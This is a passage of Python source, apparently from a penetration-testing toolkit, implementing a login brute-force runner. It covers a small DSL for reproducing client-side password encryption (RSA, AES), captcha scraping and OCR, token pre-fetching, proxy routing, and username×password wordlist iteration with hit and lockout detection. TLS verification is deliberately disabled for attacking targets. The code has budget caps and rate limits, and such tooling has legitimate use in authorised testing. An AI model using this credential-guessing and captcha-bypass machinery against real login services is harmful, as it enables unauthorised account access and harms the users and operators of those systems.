        if ch == "{":
            end = self.text.find("}", self.pos)
            if end < 0:
                raise ChainError("占位符缺少 '}'")
            name = self.text[self.pos + 1:end].strip()
            if not CHAIN_PLACEHOLDER_RE.match(name):
                raise ChainError("非法占位符名 %r（需 [A-Za-z_][A-Za-z0-9_]*）" % name)
            self.pos = end + 1
            return ("ph", name)
        if ch in "'\"":
            return ("lit", self._string())
        match = re.match(r"[A-Za-z_][A-Za-z0-9_\-]*", self.text[self.pos:])
        if not match:
            raise ChainError("无法解析的字符 %r" % ch)
        name = match.group(0)
        self.pos += len(name)
        self._skip_ws()
        if self.pos >= len(self.text) or self.text[self.pos] != "(":
            # 裸标识符：第二期增量起仅在 rsa-pkcs1v15(NAME, ...) 里作密钥名（求值期校验），
            # 其他位置求值期报「裸标识符只能作密钥名」，仍是不带病发包的硬失败。
            return ("ident", name)
        self.pos += 1
        args = []
        self._skip_ws()
        if self.pos < len(self.text) and self.text[self.pos] == ")":
            self.pos += 1
            return ("call", name, args)
        while True:
            args.append(self._expr())
            self._skip_ws()
            if self.pos >= len(self.text):
                raise ChainError("%s(...) 缺少 ')'" % name)
            nxt = self.text[self.pos]
            if nxt == ",":
                self.pos += 1
                continue
            if nxt == ")":
                self.pos += 1
                break
            raise ChainError("%s(...) 参数之间缺少 ',' 或 ')'" % name)
        return ("call", name, args)


def chain_compile(dsl):
    """编译链 DSL → AST（解析错误抛 ChainError，调用方决定 fail 或报错）。"""
    text = (dsl or "").strip()
    if not text:
        raise ChainError("--chain 为空")
    return _ChainParser(text).parse()


def chain_eval(node, env, keys=None):
    """在占位符环境 env（name → 值）下求值；返回 str 或 bytes。

    keys：--rsa-key 注册的 {NAME: 公钥对象}（第二期增量；rsa-pkcs1v15 用，缺省 None）。
    """
    kind = node[0]
    if kind == "ph":
        name = node[1]
        if name not in env:
            raise ChainError(
                "占位符 {%s} 无取值来源；可用：{user} {pass} {pwd} {captcha} {ts} {ts_ms} "
                "{nonce} 或 --pre-regex 命名的值（如 {chCode}）" % name)
        value = env[name]
        return "" if value is None else value
    if kind == "lit":
        return node[1]
    if kind == "ident":
        raise ChainError("裸标识符 %r 只能作为 rsa-pkcs1v15 的密钥名使用（字面量请加引号）"
                         % node[1])
    _, fname, args = node
    spec = CHAIN_FUNCS.get(fname)
    if spec is None:
        raise ChainError("未知链函数 %s(...)；可用：%s"
                         % (fname, ", ".join(sorted(CHAIN_FUNCS))))
    min_args, max_args, func = spec
    if len(args) < min_args or (max_args is not None and len(args) > max_args):
        raise ChainError("%s(...) 参数个数不符（期望 %s，得到 %d）"
                         % (fname, min_args if max_args == min_args
                            else ">=%d" % min_args, len(args)))
    if fname == "rsa-pkcs1v15":
        pub = _resolve_rsa_key(args[0], keys)
        return _rsa_pkcs1v15_encrypt(pub, _chain_as_bytes(chain_eval(args[1], env, keys)))
    values = [chain_eval(arg, env, keys) for arg in args]
    if fname == "aes-ecb-pkcs7":
        return _aes_ecb_pkcs7_encrypt(_chain_as_bytes(values[0]), _chain_as_bytes(values[1]))
    return func(*values)


def chain_result_text(value):
    """链最终值 → 插入请求用的文本：bytes 按 base64 文本处理（返回 (文本, 是否二进制)）。"""
    if isinstance(value, bytes):
        return base64.b64encode(value).decode("ascii"), True
    return str(value), False


def chain_placeholders(node, acc=None):
    """收集链 AST 中出现的占位符名（启动期做「有无取值来源」校验用）。"""
    if acc is None:
        acc = set()
    if node[0] == "ph":
        acc.add(node[1])
    elif node[0] == "call":
        for arg in node[2]:
            chain_placeholders(arg, acc)
    return acc


def load_chain_file(path):
    """--chain-file：读原始 DSL 文本（utf-8-sig 优先，gb18030 兜底）。"""
    if not path or not os.path.isfile(path):
        fail("--chain-file 文件不存在: %s" % path)
    with open(path, "rb") as fh:
        raw = fh.read()
    for enc in ("utf-8-sig", "gb18030"):
        try:
            return raw.decode(enc).strip()
        except (UnicodeDecodeError, LookupError):
            continue
    fail("--chain-file 无法解码（尝试 utf-8/gb18030 均失败）: %s" % path)


def parse_dry_sample(raw):
    """--dry-run-sample "k=v,k2=v2" → dict（无 '=' 的段报错）。"""
    sample = {}
    for piece in re.split(r"[,\n]+", raw or ""):
        piece = piece.strip()
        if not piece:
            continue
        if "=" not in piece:
            fail('--dry-run-sample 段需为 k=v 形式，得到: %r' % piece)
        key, _, value = piece.partition("=")
        key = key.strip()
        if not CHAIN_PLACEHOLDER_RE.match(key):
            fail("--dry-run-sample 键名非法: %r" % key)
        sample[key] = value.strip()
    return sample


def parse_pre_regex(raw):
    """--pre-regex NAME:PATTERN → (NAME, 已编译正则)。"""
    name, sep, pattern = (raw or "").partition(":")
    name = name.strip()
    pattern = pattern.strip()
    if not sep or not name or not pattern:
        fail('--pre-regex 需为 NAME:PATTERN 形式，得到: %r' % raw)
    if not CHAIN_PLACEHOLDER_RE.match(name):
        fail("--pre-regex 名字非法（需 [A-Za-z_][A-Za-z0-9_]*）: %r" % name)
    return name, compile_or_fail(pattern, "--pre-regex(%s)" % name)


def judge_fingerprint(resp):
    """判定指纹（--judge diff 用）：status + body_len + body_sha1_8 + Location + Set-Cookie 摘要。"""
    body = resp.content or b""
    try:
        set_cookies = resp.headers.get_list("set-cookie")
    except AttributeError:  # 极端 httpx 版本无 get_list
        set_cookies = [value for key, value in resp.headers.items()
                       if key.lower() == "set-cookie"]
    cookie_digest = hashlib.sha1(
        "\n".join(set_cookies).encode("utf-8", "replace")).hexdigest()[:8]
    return {
        "status": resp.status_code,
        "body_len": len(body),
        "body_sha1_8": hashlib.sha1(body).hexdigest()[:8],
        "location": resp.headers.get("location", "") or "",
        "set_cookie_sha1_8": cookie_digest,
    }


class JudgeAbort(Exception):
    """基线阶段触发既有熔断条件（锁定/429/403/连接异常）→ 交 run_attempts 走原熔断口径。"""

    def __init__(self, stopped, detail=""):
        Exception.__init__(self, "%s: %s" % (stopped, detail))
        self.stopped = stopped
        self.detail = detail


class Runner(object):
    """登录爆破执行主体：预算/停止条件/验证码预算隔离全部硬编码于此。"""

    def __init__(self, args, need_wordlists=True):
        self.args = args
        self.branch = args.branch
        self.method = (args.method or "POST").upper()
        self.url = args.url
        self.template = args.data_template
        self.pwd_transform = args.pwd_transform or "none"
        self.rate = args.rate
        self.timeout = args.timeout

        self.hostctl_path = args.hostctl_path or DEFAULT_HOSTCTL
        self.ocr_tool_path = args.ocr_tool or DEFAULT_OCR_TOOL

        self.save_dir = os.path.abspath(os.path.expanduser(args.save_dir or DEFAULT_SAVE_DIR))
        self.state_file = os.path.abspath(os.path.expanduser(
            args.state_file or os.path.join(self.save_dir, "state.json")))
        self.attempts_path = os.path.join(self.save_dir, "attempts.jsonl")
        self.success_path = os.path.join(self.save_dir, "SUCCESS.json")
        self.ledger_dir = os.path.abspath(os.path.expanduser(
            args.ledger_dir or os.path.join(self.save_dir, ".hostctl")))

        # 代理语义与 http_test.py 一致：config/env(trust_env=dsh-proxy 开关) → CLI → --no-proxy
        cli_proxy = (args.proxy or "").strip()
        if cli_proxy and "://" not in cli_proxy:
            cli_proxy = build_proxy_url(cli_proxy)
        self.effective_proxy, self.proxy_mode = resolve_effective_proxy_from_config(
            cli_proxy=cli_proxy, no_proxy=args.no_proxy)

        # 出口自证：tier 必填；src/mode/proxy 由实际代理状态与 tier 推导（规范见 verify_egress.py:63-85）
        self.egress_tier = args.egress_tier
        self.egress_src = ("cli" if ((args.proxy or "").strip() or args.no_proxy)
                           else ("env" if self.effective_proxy else "default"))
        self.egress_proxy = proxy_host_port(self.effective_proxy) or "none"
        self.egress_mode = EGRESS_TIER_MODE.get(self.egress_tier, "")
        self._validate_egress(self.egress_tier, self.egress_src, self.egress_mode, self.egress_proxy)

        if need_wordlists:
            self.userlist = load_wordlist(args.userlist)
            self.passlist = load_wordlist(args.passlist)
        else:
            self.userlist = []
            self.passlist = []

        # 响应判定
        self.success_statuses = parse_status_list(args.success_status)
        self.success_re = compile_or_fail(args.success_regex, "--success-regex")
        self.success_jsonpath = parse_jsonpath_option(args.success_jsonpath, "--success-jsonpath")
        self.fail_re = compile_or_fail(args.fail_regex, "--fail-regex")
        self.fail_jsonpath = parse_jsonpath_option(args.fail_jsonpath, "--fail-jsonpath")
        self.lock_re = compile_or_fail(args.lock_pattern, "--lock-pattern", re.IGNORECASE)
        self.remain_re = compile_or_fail(args.remain_pattern, "--remain-pattern", re.IGNORECASE)
        if self.remain_re is not None and self.remain_re.groups == 0:
            out("[warn] --remain-pattern 无捕获组，remain 数值不可得 → remain 跳过逻辑不生效")

        # 验证码参数（#4：GET 默认保持原行为；POST 支持 --captcha-body/--captcha-img-jsonpath）
        self.captcha_url = (args.captcha_url or "").strip()
        self.captcha_field = (args.captcha_field or "code").strip() or "code"
        self.ocr_mode = args.ocr_mode
        self.captcha_method = (args.captcha_method or "GET").upper()
        self.captcha_body = args.captcha_body or ""
        self.captcha_img_jsonpath = (args.captcha_img_jsonpath or "").strip()

        # 预请求 token（#6）
        self.pre_request_url = (args.pre_request_url or "").strip()
        self.token_jsonpath = (args.token_jsonpath or "").strip()
        self.token_re = compile_or_fail(args.token_regex, "--token-regex")
        self.refresh_token = bool(args.refresh_token)
        self.token = None

        # ---- 增量扩展：自定义摘要链（--chain / --chain-file / --chain-name）----
        chain_dsl = (args.chain or "").strip()
        if args.chain_file:
            chain_dsl = load_chain_file(args.chain_file)
        self.chain_dsl = chain_dsl
        self.chain_name = (args.chain_name or DEFAULT_CHAIN_NAME).strip() or DEFAULT_CHAIN_NAME
        self.chain_ast = None
        if chain_dsl:
            try:
                self.chain_ast = chain_compile(chain_dsl)
            except ChainError as exc:  # 启动期失败即 fail（exit 2），不带病发包
                fail("--chain/--chain-file 解析失败: %s" % exc)
        self.chain_placeholder = "{%s}" % self.chain_name
        self.chain_bytes_warned = False

        # ---- 增量扩展：--pre / --pre-regex 动态值预取（每次尝试前，同会话）----
        self.pre_urls = [url.strip() for url in (args.pre or []) if (url or "").strip()]
        self.pre_regexes = [parse_pre_regex(item) for item in (args.pre_regex or [])]
        self.pre_values = {}

        if self.chain_ast is not None:
            known = {"user", "pass", "pwd", "captcha", "ts", "ts_ms", "nonce"}
            known |= {name for name, _re in self.pre_regexes}
            unknown = sorted(chain_placeholders(self.chain_ast) - known)
            if unknown:
                fail("链占位符无取值来源: %s（可用 %s 或 --pre-regex 命名值）"
                     % (", ".join("{%s}" % name for name in unknown),
                        " ".join("{%s}" % name for name in sorted(known))))

        # ---- 增量扩展（第二期）：RSA 公钥注册与链引用校验（--rsa-key）----
        self.rsa_keys = dict(getattr(args, "rsa_keys", None) or {})
        self.rsa_key_list = list(getattr(args, "rsa_key_list", None) or [])
        self.rsa_refs = set()
        if self.chain_ast is not None:
            try:
                self.rsa_refs = chain_keyrefs(self.chain_ast)
            except ChainError as exc:  # 启动期失败即 fail（exit 2），不带病发包
                fail("rsa-pkcs1v15 用法错误: %s" % exc)
            unknown_keys = sorted(ref for ref in self.rsa_refs if ref not in self.rsa_keys)
            if unknown_keys:
                fail("rsa-pkcs1v15 引用的密钥名未注册: %s（用 --rsa-key NAME=PATH 提供公钥；"
                     "已注册: %s）"
                     % (", ".join(unknown_keys), ", ".join(sorted(self.rsa_keys)) or "无"))
        if self.rsa_keys and not self.rsa_refs:
            out("[warn] 已提供 --rsa-key 但链未引用任何密钥名 → 公钥不参与本次请求")

        # ---- 增量扩展：验证码文本化（--captcha-regex / --captcha-ocr）----
        self.captcha_text_re = compile_or_fail(args.captcha_regex, "--captcha-regex")
        self.captcha_ocr_flag = bool(args.captcha_ocr)

        # ---- 增量扩展：判别性登录判定（--judge diff|probe|none）----
        self.judge_mode = (args.judge or "").strip()
        self.judge_baseline_n = int(args.judge_baseline_n)
        self.judge_baseline_user = (args.judge_baseline_user or "").strip()
        self.judge_baseline_fp = None
        self.judge_diff_count = 0        # 与基线指纹**不同**的尝试数
        self.judge_compared = 0          # 已完成指纹比对的尝试数
        self.judge_probe_url = (args.judge_probe or "").strip()
        self.judge_probe_re = compile_or_fail(args.judge_probe_match, "--judge-probe-match")
        self.judge_probe_errors = 0
        self.judge_probe_consecutive_errors = 0
        self.judge_undetermined_reason = ""
        self.dry_sample = parse_dry_sample(args.dry_run_sample or DEFAULT_DRY_SAMPLE)

        # 模板占位符校验
        has_user_ph = "{user}" in self.template or "{user}" in self.url
        has_pwd_ph = "{pwd}" in self.template or "{pwd}" in self.url
        # 增量扩展：链结果占位符也算满足校验（仅在启用 --chain 时生效，原行为不变）
        has_chain_ph = self.chain_ast is not None and (
            self.chain_placeholder in self.template or self.chain_placeholder in self.url)
        if not has_user_ph and not has_pwd_ph and not has_chain_ph:
            fail('--data-template/URL 中既无 {user} 也无 {pwd} 占位符，无法爆破')
        if self.chain_ast is not None and not has_chain_ph:
            out("[warn] 已启用 --chain 但模板/URL 未出现 %s → 链计算结果不会随请求发送"
                % self.chain_placeholder)
        if "{captcha}" not in self.template \
                and (self.ocr_mode in ("reuse", "ocr") or self.captcha_text_re is not None) \
                and self.captcha_url:
            form_like = "=" in self.template and not self.template.lstrip().startswith("{")
            if form_like:
                self.template = self.template + "&" + self.captcha_field + "={captcha}"
                out("[captcha] 模板缺少 {{captcha}} 占位符，已自动追加字段 %s={captcha}" % self.captcha_field)
            else:
                out("[warn] 模板缺少 {captcha} 占位符（JSON 模板不自动追加），"
                    "验证码值不会随请求发送")

        # 请求头（#7：--headers-file 先加载，--headers 后应用，同名后者覆盖；
        # 两者共同覆盖默认 UA/Accept）
        user_pairs = []
        if args.headers_file:
            user_pairs.extend(load_headers_file(args.headers_file))
        for piece in (args.headers or []):
            user_pairs.extend(parse_headers(piece))
        user_names = {k.lower() for k, _ in user_pairs}
        base_pairs = []
        if "user-agent" not in user_names:
            base_pairs.append(("User-Agent", DEFAULT_UA))
        if "accept" not in user_names:
            base_pairs.append(("Accept", "*/*"))
        base_pairs.extend(user_pairs)
        self.base_pairs = base_pairs
        self.cookie_jar = httpx.Cookies(parse_cookie_str(args.cookies))

        # 组合与预算
        self.pwds_per_user = len(self.passlist) if self.branch == "full" \
            else min(len(self.passlist), SPRAY_PW_PER_USER)
        self.cap = self._cap()

        # 运行时状态
        self.seq = 0
        self.round_requests = 0   # 本轮（本次进程）已发登录请求数；budget 分支按此扣减 cap
        self.counters = {"requests": 0, "hits": 0, "captcha_pulls": 0,
                         "captcha_ocr_calls": 0, "captcha_failed": 0, "conn_errors": 0,
                         "pre_requests": 0, "judge_probes": 0}
        self.skipped = {"tried": 0, "locked": 0, "remain": 0}
        self.tried_list = []
        self.tried_set = set()
        self.locked_users = set()
        self.remain_skipped_users = set()
        self.hits_detail = []
        self.captcha_consecutive = 0
        self.conn_consecutive = 0
        self.fixed_code = ""
        self._last_state_seq = -1
        self._sent_count = 0

        parts = urllib.parse.urlsplit(self.url)
        port = parts.port or (443 if parts.scheme == "https" else 80)
        self.target_hostport = "%s:%s" % (parts.hostname or "", port)
        raw_ledger = args.rate_ledger
        if raw_ledger is None:
            self.rate_ledger_host = ""
        else:
            # --rate-ledger 裸旗标（不带值）→ 从 --url 推导 host:port
            self.rate_ledger_host = raw_ledger.strip() or self.target_hostport

        self.client = None

    # ---------- 组合与预算 ----------

    def combos_total(self):
        total = len(self.userlist) * self.pwds_per_user
        if self.branch == "budget":
            total = min(total, BUDGET_TOTAL)
        return total

    def _cap(self):
        max_requests = min(self.args.max_requests, MAX_REQUESTS_CEILING)
        if self.branch == "budget":
            return min(BUDGET_TOTAL, max_requests)
        return max_requests

    def _round_requests_done(self):
        """本轮已发数（budget 分支按轮计，不含历史轮次；其余分支按累计）。

        budget 分支的语义是「每次运行总尝试 ≤ BUDGET_TOTAL」，不是「该 URL 一生只能试 2 次」。
        旧实现直接拿累计 counters["requests"] 扣减 cap，导致跑过一次后 remaining 恒为 0、
        该分支永久冻结（弱口令面从此不可完成，连带认证面全部 na）。防重复发包由
        tried_set 保证：历史尝试过的组合不会重发，因此按轮计不放大请求量。
        """
        if self.branch == "budget":
            return self.round_requests
        return self.counters["requests"]

    def estimate_total_time(self):
        """规则 P3-11 预估：total_requests / 速率 → estimated_sec。

        登录请求按分支完整组合空间计（组合数不可达的大交叉正是 P3-11 要拦截
        的对象，--max-requests 预算截断不改变其收益过低的判定）；验证码拉取
        同样走 pace 限速，按 ocr 模式每尝试 1 次、reuse 模式全程 1 次计入。
        返回 (triggered, total_requests, estimated_sec)：triggered 表示落入规则
        P3-11 预估闸门触发面（full 组合数 >300 或 --max-requests 高于默认 300）。
        """
        combos = self.combos_total()
        captcha_requests = 0
        if self.ocr_mode == "ocr":
            captcha_requests = combos
        elif self.ocr_mode == "reuse":
            captcha_requests = 1
        total_requests = combos + captcha_requests
        rate = self.rate if self.rate > 0 else DEFAULT_RATE
        estimated_sec = total_requests / rate
        triggered = (self.branch == "full" and combos > FULL_BRANCH_GATE) \
            or self.args.max_requests > DEFAULT_MAX_REQUESTS
        return triggered, total_requests, estimated_sec

    def iter_combos(self):
        # 顺序固定：user 外层、pwd 内层（userlist × passlist 前 N）
        for user in self.userlist:
            for pwd in self.passlist[:self.pwds_per_user]:
                yield user, pwd

    # ---------- 限速 ----------

    def pace(self):
        """发任何请求（登录/验证码）前调用：hostctl tick 或本地 sleep 1/rate。"""
        if self.rate_ledger_host:
            self._hostctl_tick()
        else:
            if self._sent_count > 0 and self.rate > 0:
                time.sleep(1.0 / self.rate)
        self._sent_count += 1

    def _hostctl_tick(self):
        """跨进程共享限速：hostctl tick（--sleep 让其自行 sleep）。
        兼容两种 stdout：JSON {applied_sleep|sleep_ms} 或裸 sleep 建议秒数。
        hostctl 不可用时回退本地 sleep 1/rate，绝不因此漏限。"""
        fallback = 1.0 / self.rate if self.rate > 0 else 0.0
        if not os.path.isfile(self.hostctl_path):
            if self._sent_count > 0:
                time.sleep(fallback)
            return
        cmd = [sys.executable, self.hostctl_path, "tick", self.rate_ledger_host,
               "--max-rps", str(max(1, int(round(self.rate)))),
               "--dir", self.ledger_dir, "--sleep"]
        stdout = ""
        try:
            proc = subprocess.run(cmd, capture_output=True, timeout=15)
            stdout = proc.stdout.decode("utf-8", "replace").strip()
        except Exception:
            stdout = ""
        extra = 0.0
        if stdout:
            try:
                info = json.loads(stdout)
                applied = float(info.get("applied_sleep") or 0.0)
                if applied <= 0:
                    extra = float(info.get("sleep_ms") or 0.0) / 1000.0
            except ValueError:
                # 变体 hostctl：stdout 直接是建议 sleep 秒数或 0
                try:
                    extra = float(stdout)
                except ValueError:
                    extra = 0.0
            if extra > 0:
                time.sleep(extra)
        elif self._sent_count > 0:
            time.sleep(fallback)

    def _hostctl_register_ban(self, detail):
        if not os.path.isfile(self.hostctl_path):
            return
        cmd = [sys.executable, self.hostctl_path, "register", self.target_hostport,
               "banned", detail, "--dir", self.ledger_dir]
        try:
            subprocess.run(cmd, capture_output=True, timeout=10)
        except Exception:
            pass  # 情报登记失败不改变熔断决策

    # ---------- HTTP ----------

    def setup_client(self):
        timeout = httpx.Timeout(self.timeout)
        kwargs = {
            "timeout": timeout,
            # 渗透目标常见自签名证书，无人值守爆破不能因证书校验中断 → 硬编码关闭
            "verify": False,
            "follow_redirects": False,
            "cookies": self.cookie_jar,
            # trust_env=True：HTTP(S)_PROXY 环境变量（dsh-proxy 总开关）生效，
            # 与 http_test.py 语义一致；--no-proxy 时关闭
            "trust_env": True,
        }
        proxy_param = "proxy" if "proxy" in inspect.signature(httpx.Client).parameters else "proxies"
        if self.effective_proxy:
            kwargs[proxy_param] = self.effective_proxy
        if self.args.no_proxy:
            kwargs["trust_env"] = False
        self.client = httpx.Client(**kwargs)

    def _decode_body(self, resp):
        charset_match = re.search(r"charset=[\"']?([A-Za-z0-9_\-]+)",
                                  resp.headers.get("Content-Type", "") or "")
        encodings = []
        if charset_match:
            encodings.append(charset_match.group(1))
        encodings += ["utf-8", "gb18030", "latin-1"]
        for enc in encodings:
            try:
                return resp.content.decode(enc)
            except (LookupError, UnicodeDecodeError):
                continue
        return resp.content.decode("utf-8", errors="replace")

    def _match_jsonpath(self, text, path, expected):
        """JSON 命中判定：响应非 JSON 或路径缺失 → 未命中（不报错）。

        expected=None 表示字段存在即命中；否则 str(值)==expected。
        """
        try:
            data = json.loads(text)
        except (ValueError, TypeError):
            return False
        value = dotted_get(data, path)
        if value is _MISSING:
            return False
        if expected is None:
            return True
        return str(value) == expected

    def _dynamic_values(self):
        """每次尝试自动替换的动态占位符：{ts}/{ts_ms}/{nonce}。"""
        now = time.time()
        return {
            "{ts}": str(int(now)),
            "{ts_ms}": str(int(now * 1000)),
            "{nonce}": os.urandom(8).hex(),
        }

    def _transform_pwd(self, pwd):
        """--pwd-transform 作用于 {pwd} 本身：none=原文 | b64 | urlenc。"""
        if self.pwd_transform == "b64":
            return base64.b64encode(pwd.encode("utf-8")).decode("ascii")
        if self.pwd_transform == "urlenc":
            return urllib.parse.quote(pwd)
        return pwd

    def _pwd_values(self, pwd):
        """{pwd}（已按 --pwd-transform 变换）+ 独立占位符 {pwd_b64}/{pwd_urlenc}。

        原「占位符集无法生成哈希链」的限制（本 dict 的原形态/原 L654-L656）已由
        --chain 摘要链取代：见文件头「增量扩展」段、chain_eval()/_ChainParser 与
        _substituted() 中 {chain} 的注入。本方法行为与扩展前保持一致。
        """
        return {
            "{pwd}": self._transform_pwd(pwd),
            "{pwd_b64}": base64.b64encode(pwd.encode("utf-8")).decode("ascii"),
            "{pwd_urlenc}": urllib.parse.quote(pwd),
        }

    # ---------- 增量扩展：动态值预取 / 摘要链 ----------

    def refresh_pre_values(self):
        """--pre + --pre-regex：每次尝试前逐 URL GET，正则取值写入占位符命名空间。

        与登录请求共用 self.client（同一 cookie 会话）；单独计数 pre_requests，
        不计入登录请求预算。未命中的名字置空串（不影响发包）。
        """
        if not self.pre_urls:
            return
        self.pre_values = {name: "" for name, _re in self.pre_regexes}
        for url in self.pre_urls:
            self.counters["pre_requests"] += 1
            self.pace()
            try:
                resp = self.client.get(url, headers=httpx.Headers(self.base_pairs))
            except Exception as exc:
                out("[pre] GET %s 失败(%s:%s) → 该 URL 动态值置空"
                    % (mask_url_credentials(url), type(exc).__name__, exc))
                continue
            if resp.status_code != 200:
                out("[pre] GET %s HTTP %d → 该 URL 动态值置空"
                    % (mask_url_credentials(url), resp.status_code))
                continue
            text = self._decode_body(resp)
            for name, regex in self.pre_regexes:
                if self.pre_values.get(name):
                    continue
                match = regex.search(text)
                if match:
                    self.pre_values[name] = match.group(1) if match.groups() else match.group(0)

    def chain_env(self, user, pwd, code, extra=None):
        """链求值占位符环境：{user}/{pass}/{pwd}/{captcha}/{ts}/{ts_ms}/{nonce} + 预取值。"""
        now = time.time()
        env = {
            "user": user,
            "pass": pwd,
            "pwd": pwd,
            "captcha": code or "",
            "ts": str(int(now)),
            "ts_ms": str(int(now * 1000)),
            "nonce": os.urandom(8).hex(),
        }
        env.update(self.pre_values or {})
        if extra:
            env.update(extra)
        return env

    def eval_chain(self, user, pwd, code, extra=None):
        """求值 --chain，返回 (插入文本, 是否二进制)。求值失败 → fail(exit 2)。"""
        try:
            value = chain_eval(self.chain_ast, self.chain_env(user, pwd, code, extra),
                               self.rsa_keys)
        except ChainError as exc:
            fail("--chain 求值失败: %s" % exc)
        text, is_bytes = chain_result_text(value)
        if is_bytes and not self.chain_bytes_warned:
            self.chain_bytes_warned = True
            if self.rsa_refs:
                out("[rsa] 链结果为 rsa-pkcs1v15 的原始密文字节 → 按 base64 文本插入"
                    "（JSEncrypt 口径）；勿再套 base64()（会二次编码），如需十六进制请用 hex()")
            else:
                out("[warn] 链结果为二进制 → 按 base64 文本插入请求；如需其他编码请在链外层显式 "
                    "base64()/hex() 包装")
        return text, is_bytes

    def _substituted(self, user, pwd, code, extra=None):
        """占位符替换（URL 与模板均支持）：动态字段 + 密码变换 + {user}/{captcha}/{token}。

        增量扩展：--pre 提取的 {NAME} 与 --chain 结果占位符也在本处注入；链结果最后替换，
        避免链输出被后续占位符二次替换。
        """
        repl = {
            "{user}": user,
            "{captcha}": code or "",
            "{token}": self.token or "",
        }
        repl.update(self._dynamic_values())
        repl.update(self._pwd_values(pwd))
        if self.pre_values:
            for name, value in self.pre_values.items():
                repl["{%s}" % name] = value if value is not None else ""
        if self.chain_ast is not None:
            repl[self.chain_placeholder] = self.eval_chain(user, pwd, code, extra)[0]
        url = self.url
        for ph, val in repl.items():
            url = url.replace(ph, val)
        data = self.template
        for ph, val in repl.items():
            data = data.replace(ph, val)
        return url, data

    def send_attempt(self, seq, user, pwd, code, judge=True):
        """发一次登录请求（发包前先限速 pace）。返回 dict(status/text/elapsed/hit/locked/remain/error/raw_path/resp)。

        judge=False 时不做 --judge 判定（基线控制请求用）。
        """
        if self.pre_urls:
            self.refresh_pre_values()
        self.pace()
        url, data = self._substituted(user, pwd, code)
        headers = httpx.Headers(self.base_pairs)
        body = None
        if self.method == "GET":
            if data.strip():
                parts = urllib.parse.urlsplit(url)
                query = data
                merged = (parts.query + "&" + query) if parts.query else query
                url = urllib.parse.urlunsplit(
                    (parts.scheme, parts.netloc, parts.path, merged, parts.fragment))
        else:
            try:
                body, _meta = prepare_body(data, headers)
            except (ValueError, FileNotFoundError) as exc:
                return {"status": None, "text": "", "elapsed": 0.0, "hit": False,
                        "locked": False, "remain": None,
                        "error": "body_prepare: %s" % exc, "raw_path": None, "resp": None}
        t0 = time.perf_counter()
        try:
            resp = self.client.request(self.method, url, content=body, headers=headers)
        except Exception as exc:
            # 代理池坏出口的 socksio.ProtocolError 等传输层异常不继承 httpx.HTTPError，
            # 统一按连接错误处理，交由 CONN_ERROR_BREAK 熔断逻辑接管
            elapsed = time.perf_counter() - t0
            return {"status": None, "text": "", "elapsed": elapsed, "hit": False,
                    "locked": False, "remain": None,
                    "error": "%s: %s" % (type(exc).__name__, exc),
                    "raw_path": None, "resp": None}
        elapsed = time.perf_counter() - t0
        text = self._decode_body(resp)
        status = resp.status_code

        hit = False
        if status in self.success_statuses:
            if self.success_re is not None or self.success_jsonpath is not None:
                # --success-regex / --success-jsonpath 任一命中即算命中（#5）
                hit = (self.success_re is not None
                       and self.success_re.search(text) is not None) \
                    or (self.success_jsonpath is not None
                        and self._match_jsonpath(text, self.success_jsonpath[0],
                                                 self.success_jsonpath[1]))
            else:
                hit = True
        if hit and self.fail_re is not None and self.fail_re.search(text):
            hit = False
        if hit and self.fail_jsonpath is not None \
                and self._match_jsonpath(text, self.fail_jsonpath[0], self.fail_jsonpath[1]):
            hit = False
        locked = self.lock_re.search(text) is not None if self.lock_re else False
        remain = None
        if self.remain_re is not None:
            m = self.remain_re.search(text)
            if m and m.groups():
                try:
                    remain = int(m.group(1))
                except ValueError:
                    remain = None

        judge_info = None
        if judge and self.judge_mode:
            judge_info = self.apply_judge(resp, text)
            # 判定模式覆盖命中判据；--fail-regex/--fail-jsonpath 保留否决权（防误报）
            hit = bool(judge_info.get("success"))
            if hit and self.fail_re is not None and self.fail_re.search(text):
                hit = False
                judge_info["suppressed_by_fail_regex"] = True
            if hit and self.fail_jsonpath is not None \
                    and self._match_jsonpath(text, self.fail_jsonpath[0], self.fail_jsonpath[1]):
                hit = False
                judge_info["suppressed_by_fail_jsonpath"] = True

        raw_path = None
        if hit or locked or status in BANNED_STATUS \
                or (judge_info is not None and judge_info.get("success")):
            raw_path = self.save_raw(seq, resp, text)
        result = {"status": status, "text": text, "elapsed": elapsed, "hit": hit,
                  "locked": locked, "remain": remain, "error": None,
                  "raw_path": raw_path, "resp": resp}
        if judge_info is not None:
            result["judge"] = judge_info
            if judge_info.get("undetermined"):
                result["judge_undetermined"] = (judge_info.get("undetermined_reason")
                                                or judge_info.get("reason") or "判定通道不可用")
        return result

    # ---------- 增量扩展：验证码文本化 / 判别性判定 ----------

    def get_captcha_text(self):
        """--captcha-regex：验证码响应为文本时按正则取值（最多 OCR_TRIES_PER_ATTEMPT 次）。

        失败返回 (False, "") —— 调用方按 OCR 失败同一口径处理（不发登录包、不计登录预算、
        计入 captcha_failed）。响应文本另存 captcha_text_<n>.txt 作为证据。
        """
        for _try in range(OCR_TRIES_PER_ATTEMPT):
            self.counters["captcha_pulls"] += 1
            self.pace()
            try:
                resp = self.client.get(self.captcha_url,
                                       headers=httpx.Headers(self.base_pairs))
            except Exception:
                continue
            if resp.status_code != 200:
                continue
            text = self._decode_body(resp)
            try:
                with open(os.path.join(self.save_dir, "captcha_text_%d.txt"
                                       % self.counters["captcha_pulls"]),
                          "w", encoding="utf-8", errors="replace") as fh:
                    fh.write(text)
            except OSError:
                pass  # 取证留存失败不改变取值判定
            match = self.captcha_text_re.search(text)
            if match:
                return True, (match.group(1) if match.groups() else match.group(0))
        return False, ""

    def acquire_captcha(self):
        """取一次验证码值（基线阶段与主循环共用口径）：文本正则 → OCR → reuse 固定值。"""
        if self.captcha_text_re is not None:
            ok, code = self.get_captcha_text()
            if ok or not self.captcha_ocr_flag:
                return ok, code
        if self.ocr_mode == "reuse":
            return (True, self.fixed_code) if self.fixed_code else (False, "")
        if self.ocr_mode == "ocr" or self.captcha_text_re is not None:
            return self.get_captcha_fresh()
        return True, ""

    def apply_judge(self, resp, text):
        """--judge 判定入口：返回 dict（success/reason/…）；不可判别时带 undetermined 标记。"""
        if self.judge_mode == "none":
            return {"mode": "none", "success": False,
                    "reason": "judge=none：只记录、永不宣称命中"}
        if self.judge_mode == "diff":
            if self.judge_baseline_fp is None:
                return {"mode": "diff", "success": False, "undetermined": True,
                        "reason": "基线指纹缺失（未建立控制组）"}
            fingerprint = judge_fingerprint(resp)
            same = fingerprint == self.judge_baseline_fp
            self.judge_compared += 1
            if not same:
                self.judge_diff_count += 1
            return {"mode": "diff", "success": (not same),
                    "fingerprint": fingerprint,
                    "baseline_fingerprint": self.judge_baseline_fp,
